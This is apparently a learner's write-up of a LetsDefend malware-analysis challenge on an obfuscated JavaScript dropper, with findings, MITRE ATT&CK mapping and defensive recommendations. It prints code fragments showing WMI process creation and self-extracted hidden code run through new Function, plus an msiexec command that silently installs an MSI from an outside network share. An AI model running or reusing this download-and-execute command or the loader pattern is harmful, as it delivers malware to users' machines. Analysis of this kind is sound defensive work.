# LetsDefend : Obfuscated JavaScript  

## Overview

This investigation focused on analysing an obfuscated JavaScript file to identify suspicious behaviour, understand its execution flow, and determine whether it performed malicious actions.

The script used misleading comments, unusual variable formatting, and dynamically executed hidden code to make analysis more difficult.

During the investigation, I identified Windows scripting components, network drive mapping, WMI process execution, and the silent installation of an MSI package from a remote network share.

## Investigation Objectives

- Identify the obfuscation techniques used in the JavaScript file.
- Remove misleading comments and extract readable code.
- Understand the purpose of the script's ActiveX objects.
- Investigate its use of Windows Management Instrumentation (WMI).
- Identify the remote network share.
- Determine which MSI package the script attempts to install.
- Understand how hidden code is extracted and executed.

## Tools and Technologies

| Tool | Purpose |
|---|---|
| PowerShell | Extract and filter relevant script lines |
| Strings | Inspect readable strings in the sample |
| Visual Studio Code / Notepad++ | Review and analyse the JavaScript |
| Windows Script Host | Understand the script execution environment |
| WMI | Analyse process creation functionality |
| MITRE ATT&CK | Map suspicious behaviours |

## Investigation Process

### 1. Initial File Analysis

I started by opening the suspicious JavaScript file in a text editor to inspect its structure.

Several unusual characteristics were immediately visible:

- Numerous misleading comments.
- Code lines prefixed with `////////`.
- Variables with unusual naming patterns.
- Hidden code embedded inside the script.
- Dynamic execution through JavaScript's `Function` constructor.

These characteristics indicated that the script had been deliberately obfuscated to make its behaviour harder to understand.

### 2. Removing Obfuscation

I used a PowerShell filtering command to extract meaningful code lines and remove the unusual prefixes.

```powershell
strings.exe sample | findstr /R "^[^/] ^////////" | ForEach-Object { $_ -replace "^////////", "" }
```

This helped reveal the underlying script logic.

The analysis showed that the script contained both ordinary JavaScript code and additional code stored in specially prefixed lines.

### 3. Identifying ActiveX Objects

The cleaned script revealed the creation of an ActiveX object:

```javascript
var network = new ActiveXObject("WScript.Network");
```

This object provides access to Windows network-related functionality, including enumeration and mapping of network drives.

The script also created a FileSystemObject:

```javascript
var b = new ActiveXObject("Scripting.FileSystemObject");
```

This object was used to access and read the script file itself.

### 4. Investigating WMI Usage

The script accessed the Windows Management Instrumentation namespace:

```javascript
var wmi = GetObject("winmgmts:\\\\.\\root\\cimv2");
```

The namespace was:

```text
root\cimv2
```

The script used WMI process creation functionality to execute Windows commands.

In particular, it used:

```javascript
wmi.Get("Win32_Process").Create(command, null, null, null);
```

This allowed the script to execute a command through the Windows process management interface.

### 5. Analysing Network Drive Mapping

The script attempted to find an available drive letter by checking existing mapped network drives.

The drive letters were tested in descending order, starting from `Z:` and moving toward `A:`.

The function responsible for checking whether a drive was already mapped was:

```javascript
isDriveMapped(letter)
```

It used the following method to enumerate mapped drives:

```javascript
network.EnumNetworkDrives()
```

The script attempted to connect to this remote network share:

```text
\\krd6.com@80\share\
```

If the normal mapping method failed repeatedly, the script attempted an alternative approach using the Windows `net use` command.

### 6. Analysing the Alternative Execution Method

The script tracked failed connection attempts using a variable named `attempt`.

Its initial value was:

```javascript
var attempt = 0;
```

If the connection failed after more than five attempts, the script constructed a `net use` command and executed it through WMI.

It then waited for 3,000 milliseconds before checking whether the network drive had been mapped successfully.

### 7. Identifying the MSI Installation

After successfully mapping the remote share, the script attempted to install an MSI package silently.

The command was:

```text
msiexec.exe /i \\krd6.com@80\share\avp.msi /qn
```

The package name was:

```text
avp.msi
```

The `/qn` option instructs Windows Installer to perform the installation without displaying a user interface.

After the installation attempt, the script tried to remove the mapped network drive.

This behaviour was suspicious because it combined remote resource access, silent software installation, and cleanup of the mapped drive.

### 8. Investigating Hidden Code Execution

The script also contained a self-reading mechanism.

It opened its own file and searched for lines beginning with:

```text
////////
```

It extracted the content following that prefix and stored it in a variable.

The extracted code was then passed to:

```javascript
new Function(d);
```

Finally, the resulting function was executed.

This technique dynamically reconstructs and executes hidden JavaScript code, making static analysis more difficult.

## Key Findings

| Investigation Question | Finding |
|---|---|
| ActiveX object created for network operations | `WScript.Network` |
| WMI namespace | `root\cimv2` |
| Initial attempt value | `0` |
| Network drive enumeration method | `network.EnumNetworkDrives` |
| Delay after executing `net use` | `3000` milliseconds |
| MSI package | `avp.msi` |
| Failure message | `Failed.` |
| Function checking mapped drives | `isDriveMapped` |
| Remote network share | `\\krd6.com@80\share\` |
| Process creation method | `Win32_Process.Create` |
| Hidden code execution method | `new Function(d)` |

## Security Analysis

The investigation revealed several suspicious behaviours:

- **Obfuscated code:** Misleading comments and unusual prefixes concealed parts of the script.
- **Dynamic execution:** Hidden code was extracted and executed using the JavaScript `Function` constructor.
- **Network access:** The script attempted to map a remote network share.
- **WMI process creation:** WMI was used to execute system commands.
- **Silent installation:** An MSI package was installed without a visible interface.
- **Cleanup:** The mapped network drive was removed after the installation attempt.

The combination of these behaviours indicates a suspicious software installation mechanism. The script should be treated as potentially malicious and investigated in an isolated environment.

The script's behaviour alone does not establish whether the MSI installation succeeded or what the installed package ultimately did.

## MITRE ATT&CK Mapping

| Technique ID | Technique | Observed Behaviour |
|---|---|---|
| T1027 | Obfuscated Files or Information | Misleading comments, unusual prefixes, and hidden code |
| T1059.007 | JavaScript | JavaScript used to execute script functionality |
| T1047 | Windows Management Instrumentation | WMI used for process creation |
| T1105 | Ingress Tool Transfer | Remote network share used to access an MSI package |
| T1218.007 | System Binary Proxy Execution: Msiexec | Windows Installer invoked to install an MSI package |

These mappings describe observed behaviours and do not independently establish the full purpose or outcome of the downloaded MSI.

## Security Recommendations

- Inspect suspicious JavaScript files before execution.
- Monitor Windows Script Host activity involving unusual ActiveX objects.
- Monitor WMI process creation for unexpected command execution.
- Investigate applications launched through `msiexec.exe`, especially silent installations.
- Monitor connections to unusual remote network shares.
- Restrict unnecessary access to external network resources.
- Use endpoint detection tools to identify suspicious script execution.
- Preserve suspicious files and related logs for further malware analysis.
- Analyse unknown MSI packages in an isolated sandbox before deployment.

## Skills Demonstrated

- JavaScript static analysis
- Obfuscated script investigation
- PowerShell text filtering
- Windows Script Host analysis
- ActiveX object investigation
- Windows Management Instrumentation analysis
- Network drive mapping analysis
- MSI installation analysis
- Dynamic code execution detection
- MITRE ATT&CK mapping
- Malware analysis fundamentals

## Conclusion

I completed the Obfuscated JavaScript investigation by analysing the script structure, removing misleading formatting, and reconstructing its execution flow.

The investigation revealed that the script used `WScript.Network`, FileSystemObject, and WMI to map a remote network share and execute a silent MSI installation. I also identified a self-reading mechanism that extracted hidden code and executed it dynamically.

This investigation improved my understanding of JavaScript obfuscation, Windows scripting technologies, WMI-based process execution, and suspicious software installation behaviour.

---

**Platform:** LetsDefend  
**Challenge:** Obfuscated JavaScript    
**Category:** Malware Analysis  
**Focus:** JavaScript | Obfuscation | ActiveX | WMI | Network Drive Mapping

*This documentation is for educational and defensive cybersecurity purposes.*